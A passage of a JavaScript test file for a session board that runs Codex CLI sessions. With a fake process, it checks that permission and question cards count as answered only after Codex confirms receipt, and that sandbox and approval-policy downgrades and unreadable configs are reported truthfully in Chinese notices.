  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  const seen = [];
  ch.subscribe(c.sessionId, { write: (x) => seen.push(JSON.parse(x.slice(6))), on: () => {} });
  ch.send(c.sessionId, '跑'); await ticks(8);
  const card = seen.find((e) => e.type === 'permission');
  assert.ok(card);
  const write = c.proc.stdin.write.bind(c.proc.stdin);
  c.proc.stdin.write = (line, cb) => { if (cb) setImmediate(() => cb(new Error('EPIPE'))); return true; };   // failed: the line never reaches Codex (so no confirmation either)
  const r = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
  assert.strictEqual(r.ok, false, 'a write that fails in its callback is not reported approved');
  assert.match(r.error, /授權沒有送出去.*卡片還在/);
  assert.strictEqual(c.pending.size, 1, 'the card stays instead of a standing false success');
  assert.ok(!seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId), 'no 已核准 was shown');
  assert.ok(seen.some((e) => e.type === 'notice' && /授權沒有送出去/.test(e.text)), 'and it is said in the conversation');
  ch.stop(c.sessionId); await ticks(6);
  ch.shutdown();
});

test('unreadable user config: the stuck values are labelled, the marker kept, nothing guessed (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
  fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), 'profile = "work"\n');
  const state = { eff: { sandbox: 'danger-full-access', approvalPolicy: 'never' }, codexHome: path.join(d, 'codexhome') };
  const fake = stickyFake(state);
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-old';
  ch.send(c.sessionId, '繼續'); await ticks(10);
  const resumes = fake.calls[0].sent.filter((m) => m.method === 'thread/resume');
  assert.ok(!('sandbox' in resumes[0].params) && !('approvalPolicy' in resumes[0].params), 'no guessed override');
  assert.ok(c.log.some((x) => x.role === 'notice' && /讀不懂/.test(x.text) && /danger-full-access/.test(x.text)), 'said in the conversation');
  assert.strictEqual(!!c.codexAppServer, false, 'marker kept: fixing the config lets the next turn unstick');
  assert.strictEqual(ch.accessSourceFor(c), 'legacy', 'the mode line does not claim a card will come');
  ch.shutdown();
});

test('config edited into an unreadable shape after alignment: labelled legacy, retried when readable (red-blue 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
  fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), 'profile = "work"\n');
  const state = { eff: { sandbox: 'workspace-write', approvalPolicy: 'on-request' }, codexHome: path.join(d, 'codexhome') };
  const fake = stickyFake(state);
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-a'; c.codexAppServer = true; c.codexStickyFrom = 'aligned'; c.codexCfgFp = 'old-fingerprint';
  c.codexSticky = { sandbox: 'workspace-write', approvalPolicy: 'on-request' };
  ch.send(c.sessionId, '繼續'); await ticks(10);
  assert.strictEqual(ch.accessSourceFor(c), 'legacy', 'not labelled as card-coming while the config cannot be read');
  assert.ok(c.log.some((x) => x.role === 'notice' && /讀不懂/.test(x.text)));
  ch.shutdown();
});

test('the same unsupported Codex request asked twice writes its notice once (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-unsup' }) && msg.method === 'turn/start') {
      lines(p, [
        { id: 41, method: 'mcpServer/elicitation/request', params: {} },
        { id: 42, method: 'mcpServer/elicitation/request', params: {} },
      ]);
    }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  ch.send(c.sessionId, '跑'); await ticks(10);
  assert.strictEqual(c.log.filter((x) => x.role === 'notice' && /還不支援的請求/.test(x.text)).length, 1, 'one sentence, written once');
  ch.stop(c.sessionId); await ticks(6);
  ch.shutdown();
});

test('a Codex downgrade is shown as the actual values, in all its shapes (review 2026-12-21)', async () => {
  // config workspace-write, Codex reports read-only on an ordinary turn;
  // config danger/never downgraded to workspace-write/on-request on an
  // unstick; approval alone downgraded never -> on-request. In each the
  // mode line source is the actual values, not 照它自己的設定, and it
  // stays that way after the turn (not only a one-time notice).
  for (const [config, eff, setup] of [
    ['sandbox_mode = "workspace-write"\napproval_policy = "on-request"\n', { sandbox: 'read-only', approvalPolicy: 'on-request' }, 'aligned'],
    ['sandbox_mode = "danger-full-access"\napproval_policy = "never"\n', { sandbox: 'workspace-write', approvalPolicy: 'on-request' }, 'exec-era'],
    ['sandbox_mode = "workspace-write"\napproval_policy = "never"\n', { sandbox: 'workspace-write', approvalPolicy: 'on-request' }, 'exec-era'],
  ]) {
    const d = tmp(), file = path.join(d, 'channels.json');
    fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
    fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), config);
    const state = { eff: { ...eff }, honor: false, codexHome: path.join(d, 'codexhome') };
    const fake = stickyFake(state);
    const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
    const c = ch.create(d, undefined, { provider: 'codex' });
    c.threadId = 'th-dg';
    if (setup === 'aligned') {
      c.codexAppServer = true; c.codexStickyFrom = 'aligned';
      c.codexSticky = { sandbox: 'workspace-write', approvalPolicy: 'on-request' };
      c.codexCfgFp = Codex.configAuth(path.join(d, 'codexhome')).fingerprint;
    }
    ch.send(c.sessionId, '繼續'); await ticks(10);
    assert.ok(fake.calls[0].sent.some((m) => m.method === 'turn/start'), eff.sandbox + ': the downgraded turn ran');
    assert.strictEqual(ch.accessFor(c), '', 'accessFor stays the spawn instruction, not an imposed downgrade');
    assert.strictEqual(ch.accessSourceFor(c), 'actual', eff.sandbox + '/' + eff.approvalPolicy + ': mode line shows actual, not the config');
    const detail = ch.accessDetailFor(c);
    assert.deepStrictEqual([detail.sandbox, detail.approvalPolicy], [eff.sandbox, eff.approvalPolicy]);
    assert.ok(detail.wantSandbox && detail.wantSandbox !== detail.sandbox || detail.wantApproval !== detail.approvalPolicy,
      'the config it differs from rides along: ' + JSON.stringify(detail));
    assert.ok(c.log.some((x) => x.role === 'notice' && x.text.includes(eff.sandbox)), 'said in the conversation too');
    ch.shutdown();
  }
});

test('an override ignored at the old stricter value is retried, not recorded as a downgrade (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  fs.mkdirSync(path.join(d, 'codexhome'), { recursive: true });
  fs.writeFileSync(path.join(d, 'codexhome', 'config.toml'), 'sandbox_mode = "danger-full-access"\napproval_policy = "never"\n');
  // the thread sticks at the board-imposed workspace-write/never and
  // Codex ignores the override back to the user's danger/never
  const state = { eff: { sandbox: 'workspace-write', approvalPolicy: 'never' }, honor: false, codexHome: path.join(d, 'codexhome') };
  const fake = stickyFake(state);
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  c.threadId = 'th-ig'; c.codexAppServer = true; c.codexStickyFrom = 'access';
  c.codexSticky = { sandbox: 'workspace-write', approvalPolicy: 'never' };
  ch.send(c.sessionId, '繼續'); await ticks(10);
  assert.ok(!fake.calls[0].sent.some((m) => m.method === 'turn/start'), 'first time: not run as a supposed downgrade');
  assert.ok(c.log.some((x) => x.role === 'error' && /沒有接受看板送回去的授權設定/.test(x.text)), 'said as an ignored override: ' + JSON.stringify(c.log));
  assert.strictEqual(ch.accessSourceFor(c), 'legacy', 'still labelled not-yet-aligned, so the retry is owed');
  ch.send(c.sessionId, '再試'); await ticks(10);
  const resumes = fake.calls[1].sent.filter((m) => m.method === 'thread/resume');
  assert.deepStrictEqual([resumes[0].params.sandbox, resumes[0].params.approvalPolicy], ['danger-full-access', 'never'],
    'the override is sent again on the next process first resume');
  assert.ok(fake.calls[1].sent.some((m) => m.method === 'turn/start'), 'after the retry the same values run as Codex actual, not a brick');
  assert.ok(c.log.some((x) => x.role === 'notice' && /仍回報解除前的授權/.test(x.text)), 'and that is said honestly');
  assert.strictEqual(ch.accessSourceFor(c), 'actual');
  assert.strictEqual(ch.accessDetailFor(c).sandbox, 'workspace-write');
  ch.shutdown();
  // a downgrade Codex chose itself lands somewhere other than the old
  // sticky value: it runs at once, no retry owed
  const d2 = tmp(), file2 = path.join(d2, 'channels.json');
  fs.mkdirSync(path.join(d2, 'codexhome'), { recursive: true });
  fs.writeFileSync(path.join(d2, 'codexhome', 'config.toml'), 'sandbox_mode = "danger-full-access"\napproval_policy = "never"\n');
  const state2 = { eff: { sandbox: 'workspace-write', approvalPolicy: 'never' }, honor: false, codexHome: path.join(d2, 'codexhome') };
  const fake2 = stickyFake(state2);
  const ch2 = new Channels(file2, { spawn: fake2.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d2 });
  const c2 = ch2.create(d2, undefined, { provider: 'codex' });
  c2.threadId = 'th-sd'; c2.codexAppServer = true; c2.codexStickyFrom = 'access'; c2.codexAccess = 'read-only';
  c2.codexSticky = { sandbox: 'read-only', approvalPolicy: 'never' };   // old value differs from the reported downgrade
  ch2.send(c2.sessionId, '繼續'); await ticks(10);
  assert.ok(fake2.calls[0].sent.some((m) => m.method === 'turn/start'), 'a self-chosen downgrade runs without a retry round');
  assert.ok(c2.log.some((x) => x.role === 'notice' && /降為 workspace-write/.test(x.text)));
  assert.strictEqual(ch2.accessSourceFor(c2), 'actual');
  ch2.shutdown();
});

test('an answer is approved only once delivery is confirmed: dead process, closed stdin, stuck process (review 2026-12-21)', async () => {
  const setup = async (opts) => {
    const d = tmp(), file = path.join(d, 'channels.json');
    const fake = fakeCodexRpc((p, msg, call, n) => {
      if (codexHandshake(p, msg, call, n, { threadId: 'th-ans' }) && msg.method === 'turn/start') {
        lines(p, [{ id: 3, method: 'item/commandExecution/requestApproval', params: { itemId: 'i1', threadId: 'th-ans', command: 'ls' } }]);
      }
    });
    const ch = new Channels(file, Object.assign({ spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d }, opts));
    const c = ch.create(d, undefined, { provider: 'codex' });
    const seen = [];
    ch.subscribe(c.sessionId, { write: (x) => seen.push(JSON.parse(x.slice(6))), on: () => {} });
    ch.send(c.sessionId, '跑'); await ticks(8);
    const card = seen.find((e) => e.type === 'permission');
    assert.ok(card);
    return { ch, c, seen, card };
  };
  { // the process ended just before the press, unnoticed: EPIPE in the callback
    const { ch, c, seen, card } = await setup();
    c.proc.stdin.write = (line, cb) => { c.proc.exitCode = 1; if (cb) setImmediate(() => cb(Object.assign(new Error('write EPIPE'), { code: 'EPIPE' }))); return true; };
    const r = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    assert.strictEqual(r.ok, false, 'not shown approved');
    assert.match(r.error, /程序已經結束，授權沒有送出去，這張卡已經收下/);
    assert.ok(!/可以再按一次/.test(r.error), 'a dead card is not offered for another press');
    assert.strictEqual(c.pending.size, 0, 'the dead card is taken down');
    assert.ok(!seen.some((e) => e.type === 'permission-done' && e.allow), 'no 已核准 reached the page');
    assert.ok(c.log.some((x) => x.role === 'notice' && /程序已經結束，剛才的授權沒有送出去/.test(x.text)), 'the ending is explained in the conversation');
    ch.shutdown();
  }
  { // stdin already closed while the process still stands
    const { ch, c, seen, card } = await setup();
    c.proc.stdin.writableEnded = true;
    const r = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    assert.strictEqual(r.ok, false, 'a closed channel is not a success');
    assert.match(r.error, /輸入通道已經關了，授權沒有送出去/);
    assert.strictEqual(c.pending.size, 1, 'the card stays: it was not answered');
    assert.strictEqual(ch.status(c), 'waiting', 'still waiting, not 執行中 over a lost answer');
    assert.ok(!seen.some((e) => e.type === 'permission-done'), 'the card was not taken down as approved');
    assert.ok(c.log.some((x) => x.role === 'notice' && /輸入通道已經關了/.test(x.text)));
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // the process is stuck not reading: no flush confirmation
    const { ch, c, seen, card } = await setup({ answerMs: 50 });
    const write = c.proc.stdin.write.bind(c.proc.stdin);
    c.proc.stdin.write = () => true;   // buffered into nowhere, callback never comes
    const first = ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    const second = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    assert.strictEqual(second.ok, false); assert.match(second.error, /正在送出，還沒確認送達/);
    const r = await first;
    assert.strictEqual(r.ok, false, 'unconfirmed is not approved');
    assert.match(r.error, /剛才的核准送出後沒有確認送達.*先不算數，卡片還在/);
    assert.strictEqual(c.pending.size, 1, 'the card stays waiting');
    assert.strictEqual(ch.status(c), 'waiting');
    assert.ok(!seen.some((e) => e.type === 'permission-done'), 'no 已核准 reached the page');
    c.proc.stdin.write = write;   // it reads again: the same card can still be answered
    assert.strictEqual((await ch.answer(c.sessionId, card.requestId, true, undefined, 'once')).ok, true);
    assert.strictEqual(c.pending.size, 0);
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
});

test('a Codex approval is delivered only when Codex says it has it (serverRequest/resolved, measured on codex-cli 0.153.4 2026-12-21)', async () => {
  const setup = async (opts, o = {}) => {
    const d = tmp(), file = path.join(d, 'channels.json');
    const fake = fakeCodexRpc((p, msg, call, n) => {
      if (codexHandshake(p, msg, call, n, { threadId: 'th-rs' }) && msg.method === 'turn/start') {
        lines(p, [o.ask
          ? { id: 7, method: 'item/tool/requestUserInput', params: { itemId: 'i1', threadId: 'th-rs', questions: [{ id: 'q1', question: '用哪個？', header: '選', options: [{ label: 'A' }, { label: 'B' }] }] } }
          : { id: 7, method: 'item/commandExecution/requestApproval', params: { itemId: 'i1', threadId: 'th-rs', command: 'ls' } }]);
      }
    });
    const ch = new Channels(file, Object.assign({ spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d }, opts));
    const c = ch.create(d, undefined, { provider: 'codex' });
    const seen = [];
    ch.subscribe(c.sessionId, { write: (x) => seen.push(JSON.parse(x.slice(6))), on: () => {} });
    ch.send(c.sessionId, '跑'); await ticks(8);
    const card = seen.find((e) => e.type === 'permission');
    assert.ok(card);
    return { ch, c, seen, card };
  };
  // a write that reaches the pipe but no confirmation follows (the fake's own resolved is held back)
  const silentWrite = (c) => { c.proc.stdin.write = (line, cb) => { if (cb) setImmediate(cb); return true; }; };
  { // confirmed before the write's own callback: delivered all the same
    const { ch, c, seen, card } = await setup();
    c.proc.stdin.write = (line, cb) => { lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-rs', requestId: 7 } }]); if (cb) setImmediate(cb); return true; };
    assert.deepStrictEqual(await ch.answer(c.sessionId, card.requestId, true, undefined, 'once'), { ok: true });
    assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId && e.allow === true));
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // written, never confirmed: not approved, the card stays; a late confirmation takes it down as the decision sent
    const { ch, c, seen, card } = await setup({ answerMs: 40 });
    silentWrite(c);
    const r = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    assert.strictEqual(r.ok, false);
    assert.match(r.error, /剛才的核准已寫給 Codex，但它沒有回覆收到，先不算數，卡片還在/);
    assert.strictEqual(c.pending.size, 1); assert.strictEqual(ch.status(c), 'waiting');
    assert.ok(!seen.some((e) => e.type === 'permission-done'), 'no 已核准 reached the page');
    lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-rs', requestId: 7 } }]);
    assert.strictEqual(c.pending.size, 0, 'confirmed later: taken down');
    assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId && e.allow === true), 'as the approval it was, not as denied');
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // written, then the process ended before confirming: not "not sent" (it was), not approved; the card comes down
    const { ch, c, seen, card } = await setup({ answerMs: 2000 });
    silentWrite(c);
    const pr = ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    await ticks(3); c.proc.exitCode = 0; c.proc.emit('exit', 0);
    const r = await pr;
    assert.strictEqual(r.ok, false);
    assert.match(r.error, /確認收到授權之前就結束了，不確定它有沒有照做/);
    assert.ok(!/可以再按一次|沒有送出去/.test(r.error));
    assert.strictEqual(c.pending.size, 0);
    assert.ok(!seen.some((e) => e.type === 'permission-done' && e.allow), 'not shown approved');
    ch.shutdown();
  }
  { // a write error whose exit follows a moment later: a dead process, not "press again"
    const { ch, c, seen, card } = await setup();
    c.proc.stdin.write = (line, cb) => { if (cb) setImmediate(() => cb(Object.assign(new Error('write EPIPE'), { code: 'EPIPE' }))); setTimeout(() => { c.proc.exitCode = 1; c.proc.emit('exit', 1); }, 30); return true; };
    const r = await ch.answer(c.sessionId, card.requestId, true, undefined, 'once');
    assert.strictEqual(r.ok, false);
    assert.match(r.error, /程序已經結束，授權沒有送出去，這張卡已經收下/);
    assert.ok(!/可以再按一次/.test(r.error));
    assert.strictEqual(c.pending.size, 0);
    assert.ok(!seen.some((e) => e.type === 'permission-done' && e.allow));
    ch.shutdown();
  }
  { // written, unconfirmed: another decision is not sent over it (its confirmation would read as the second's); the same one may be
    const { ch, c, seen, card } = await setup({ answerMs: 40 });
    silentWrite(c);
    assert.match((await ch.answer(c.sessionId, card.requestId, true, undefined, 'once')).error, /沒有回覆收到/);
    let writes = 0; const w = c.proc.stdin.write; c.proc.stdin.write = (l, cb) => { writes++; return w(l, cb); };
    const r = await ch.answer(c.sessionId, card.requestId, false);
    assert.strictEqual(r.ok, false); assert.match(r.error, /剛才的核准可能已經送到 Codex，還在等它確認收到，不能改成拒絕；要再按只能按同一個/);
    assert.strictEqual(writes, 0, 'nothing written for the other decision');
    lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-rs', requestId: 7 } }]);
    assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId && e.allow === true), 'confirmed as the approval it was');
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // the write reported an error but Codex confirmed it has the answer: delivered, the card comes down
    const { ch, c, seen, card } = await setup();
    c.proc.stdin.write = (line, cb) => { lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-rs', requestId: 7 } }]); if (cb) setImmediate(() => cb(new Error('write EPIPE'))); return true; };
    assert.deepStrictEqual(await ch.answer(c.sessionId, card.requestId, true, undefined, 'once'), { ok: true });
    assert.strictEqual(c.pending.size, 0);
    assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId && e.allow === true));
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // the write reported an error and Codex confirmed a moment later, while the board waited to see whether it had ended: delivered
    const { ch, c, seen, card } = await setup();
    c.proc.stdin.write = (line, cb) => { if (cb) setImmediate(() => cb(new Error('write EPIPE'))); setTimeout(() => lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-rs', requestId: 7 } }]), 40); return true; };
    const t0 = Date.now();
    assert.deepStrictEqual(await ch.answer(c.sessionId, card.requestId, true, undefined, 'once'), { ok: true });
    assert.ok(Date.now() - t0 < 250, 'the confirmation ends the wait at once, not after the whole 300 ms');
    assert.strictEqual(c.pending.size, 0);
    assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId && e.allow === true), 'shown as the approval it was');
    assert.ok(!seen.some((e) => e.type === 'permission-done' && e.allow === false));
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // never flushed (timeout): the text says it may have arrived and only the same choice can be pressed; a question card says answer, not approve
    const { ch, c, card } = await setup({ answerMs: 40 }, { ask: true });
    c.proc.stdin.write = () => true;   // no callback: the flush never comes
    const r = await ch.answer(c.sessionId, card.requestId, true, { q1: 'A' });
    assert.strictEqual(r.ok, false);
    assert.match(r.error, /^剛才的回答送出後沒有確認送達.*先不算數，卡片還在，可以再按一次（它可能已經收到，只能按同一個）。$/);
    const r2 = await ch.answer(c.sessionId, card.requestId, false);
    assert.match(r2.error, /^剛才的回答可能已經送到 Codex，還在等它確認收到，不能改成「不回答」；要再按只能按同一個。$/);
    assert.ok(!/核准|拒絕/.test(r.error + r2.error), 'no approve/deny words on a question card');
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
  { // a question card whose answer could not be written: says the answer, not an approval, was not sent
    const { ch, c, card } = await setup({}, { ask: true });
    c.proc.stdin.write = (line, cb) => { if (cb) setImmediate(() => cb(new Error('write EPIPE'))); return true; };
    const r = await ch.answer(c.sessionId, card.requestId, true, { q1: 'A' });
    assert.strictEqual(r.error, '看板連不到 Codex 程序，剛才的回答沒有送出去，卡片還在，可以再按一次。');
    c.proc.stdin.writableEnded = true;
    const r2 = await ch.answer(c.sessionId, card.requestId, true, { q1: 'A' });
    assert.match(r2.error, /^Codex 的輸入通道已經關了，回答沒有送出去，卡片還在；/);
    c.proc.exitCode = 1;
    const r3 = await ch.answer(c.sessionId, card.requestId, true, { q1: 'A' });
    assert.strictEqual(r3.error, 'Codex 程序已經結束，回答沒有送出去，這張卡已經收下');
    ch.shutdown();
  }
  { // the same with 不回答 pressed: the text says that is what was not sent
    const { ch, c, card } = await setup({}, { ask: true });
    c.proc.stdin.write = (line, cb) => { if (cb) setImmediate(() => cb(new Error('write EPIPE'))); return true; };
    const r = await ch.answer(c.sessionId, card.requestId, false);
    assert.strictEqual(r.error, '看板連不到 Codex 程序，剛才的「不回答」沒有送出去，卡片還在，可以再按一次。');
    c.proc.exitCode = 1;
    const r2 = await ch.answer(c.sessionId, card.requestId, false);
    assert.strictEqual(r2.error, 'Codex 程序已經結束，「不回答」沒有送出去，這張卡已經收下');
    ch.shutdown();
  }
  { // Codex resolving a request itself (no answer from the board) still takes the card down as not approved
    const { ch, c, seen, card } = await setup();
    lines(c.proc, [{ method: 'serverRequest/resolved', params: { threadId: 'th-rs', requestId: 7 } }]);
    assert.strictEqual(c.pending.size, 0);
    assert.ok(seen.some((e) => e.type === 'permission-done' && e.requestId === card.requestId && e.allow === false));
    ch.stop(c.sessionId); await ticks(4); ch.shutdown();
  }
});

test('the same notice on a later turn is said again; repeats in one turn are not (review 2026-12-21)', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodexRpc((p, msg, call, n) => {
    if (codexHandshake(p, msg, call, n, { threadId: 'th-note' }) && msg.method === 'turn/start') {
      lines(p, [
        { id: 41, method: 'mcpServer/elicitation/request', params: {} },
        { id: 42, method: 'mcpServer/elicitation/request', params: {} },
      ]);
      turnDone(p, {});
    }
  });
  const ch = new Channels(file, { spawn: fake.spawn, codexBin: () => '/fake/codex', codexSync: noSync, homeDir: d });
  const c = ch.create(d, undefined, { provider: 'codex' });
  const notices = () => c.log.filter((x) => x.role === 'notice' && /還不支援的請求/.test(x.text)).length;
  ch.send(c.sessionId, '一'); await ticks(10);
  assert.strictEqual(notices(), 1, 'asked twice in one turn, written once');
  ch.send(c.sessionId, '二'); await ticks(10);
  assert.strictEqual(notices(), 2, 'the same thing on a later turn is said again, not silenced for the conversation');
  // an ongoing provider warning cools down instead of following every turn
  assert.strictEqual(ch._noticeOnce(c, '警告甲', false, 'warning'), true);
  c._noticeSeq = (c._noticeSeq || 0) + 1;
  assert.strictEqual(ch._noticeOnce(c, '警告甲', false, 'warning'), false, 'within the cooldown, not repeated');
  ch.shutdown();
});

test('an MCP step shows what the tool answered, a subagent step which one and how far (2026-12-23)', () => {
  const step = (item) => Codex.normalize('item/completed', { item }, new Map())[0];
  const mcp = step({ type: 'mcpToolCall', id: 'e1', server: 'session-board-verify', tool: 'echo', arguments: {}, status: 'completed', result: { content: [{ type: 'text', text: 'SBVERIFY7F3A-MCP' }] } });
  assert.strictEqual(mcp.detail, 'SBVERIFY7F3A-MCP');
  assert.strictEqual(step({ type: 'mcpToolCall', id: 'e2', server: 's', tool: 't', status: 'failed', error: { message: '壞了' } }).detail, '壞了');
  const sub = step({ type: 'subAgentActivity', id: 'c1', kind: 'completed', agentThreadId: 'x', agentPath: '/root/session_board_verification' });
  assert.strictEqual(sub.detail, '子代理 session_board_verification 完成');
});
